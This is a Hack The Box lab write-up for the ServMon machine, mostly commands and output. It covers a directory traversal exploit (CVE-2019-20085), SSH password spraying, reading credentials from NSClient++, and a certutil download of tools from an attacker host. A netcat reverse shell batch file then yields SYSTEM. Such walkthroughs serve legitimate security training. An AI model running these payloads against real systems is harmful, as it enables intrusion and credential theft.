---
layout: post
title: "HTB - ServMon"
date: 2026-11-27
categories: [HackTheBox, Windows]
tags: [htb, writeup, windows, ftp, nvms, cve-2019-20085, directory-traversal, nsclient, privesc, ssh-tunneling]
description: "NVMS-1000 directory traversal (CVE-2019-20085) leaks a password list; SSH pivot exposes NSClient++ internals for a SYSTEM shell via script injection."
---

# Enumeration

```bash
sudo nmap -p 21,22,80,135,139,445,5666,6063,6699,8443 -sVC 10.129.227.77 --min-rate 1000
PORT     STATE SERVICE       VERSION
21/tcp   open  ftp           Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed
22/tcp   open  ssh           OpenSSH for_Windows_8.0
80/tcp   open  http
|_http-title: Site doesn't have a title (redirects to Pages/login.htm)
8443/tcp open  ssl/https-alt
|_http-title: NSClient++
```

Two applications stand out: an unnamed web service on port 80 (turns out to be NVMS-1000) and **NSClient++** on 8443. Anonymous FTP is also open.

## FTP — Information Gathering

FTP exposes a `Users` directory with two subfolders: `Nadine` and `Nathan`.

```
ftp> get "Users/Nathan/Notes to do.txt"
1) Change the password for NVMS - Complete
3) Upload the passwords
4) Remove public access to NVMS
5) Place the secret files in SharePoint
```

```
ftp> get "Users/Nadine/Confidential.txt"
Nathan,
I left your Passwords.txt file on your Desktop. Please remove this once
you have edited it yourself and place it back into the secure folder.
```

Nathan has a `Passwords.txt` on his Desktop and public NVMS access was not yet removed — both facts are actionable.

---

# Foothold

## CVE-2019-20085 — NVMS-1000 Directory Traversal

NVMS-1000 is vulnerable to unauthenticated directory traversal. Arbitrary files can be read by prepending `../` sequences to the path in a GET request:

```http
GET ../../../../../../../../../../../../../Users/Nathan/Desktop/Passwords.txt HTTP/1.1
Host: 10.129.227.77
Cookie: dataPort=6063
```

```
1nsp3ctTh3Way2Mars!
Th3r34r3To0M4nyTrait0r5!
B3WithM30r4ga1n5tMe
L1k3B1gBut7s@W0rk
0nly7h3y0unGWi11F0l10w
IfH3s4b0Utg0t0H1sH0me
Gr4etN3w5w17hMySk1Pa5$
```

## SSH Credential Spray

Spray the recovered password list against both known usernames over SSH:

```bash
hydra -l nadine -P passwords.txt ssh://10.129.227.77
[22][ssh] host: 10.129.227.77   login: nadine   password: L1k3B1gBut7s@W0rk
```

```bash
ssh nadine@10.129.227.77
nadine@SERVMON C:\Users\Nadine\Desktop> type user.txt
```

---

# Privilege Escalation

## NSClient++ — Credentials from Config File

NSClient++ is installed under `C:\Program Files\NSClient++`. Its configuration file is readable by `nadine`:

```
nadine@SERVMON C:\Program Files\NSClient++> type nsclient.ini
[/settings/default]
password = ew2x6SsGTxjRwXOT
allowed hosts = 127.0.0.1
```

The web interface is restricted to localhost — connecting from an external IP fails regardless of the password. SSH port forwarding resolves this:

```bash
ssh -L 8443:127.0.0.1:8443 nadine@10.129.227.77
```

Browse to `https://127.0.0.1:8443` and authenticate with `ew2x6SsGTxjRwXOT`.

## NSClient++ Script Execution → SYSTEM Shell

NSClient++ runs as `SYSTEM` and allows authenticated users to register and execute custom scripts. The strategy is to upload a reverse shell batch file and `nc.exe`, register the script through the web UI, then trigger it.

Upload tools via `certutil`:

```bash
nadine@SERVMON C:\Windows\Temp> certutil.exe -urlcache -split -f http://10.10.15.140:8000/evil.bat
nadine@SERVMON C:\Windows\Temp> certutil.exe -urlcache -split -f http://10.10.15.140:8000/nc.exe
```

`evil.bat` content:

```bat
@echo off
c:\Windows\Temp\nc.exe 10.10.15.140 443 -e cmd.exe
```

In the NSClient++ web UI:

1. **Settings** → **Add new** → register `evil.bat` as a script (e.g. named `myshell`)
2. **Control** → **Reload** to apply the new configuration
3. **Queries** → run `myshell`

```bash
nc -nlvvp 443
connect to [10.10.15.140] from (UNKNOWN) [10.129.227.77] 50242

C:\Program Files\NSClient++> whoami
nt authority\system
```
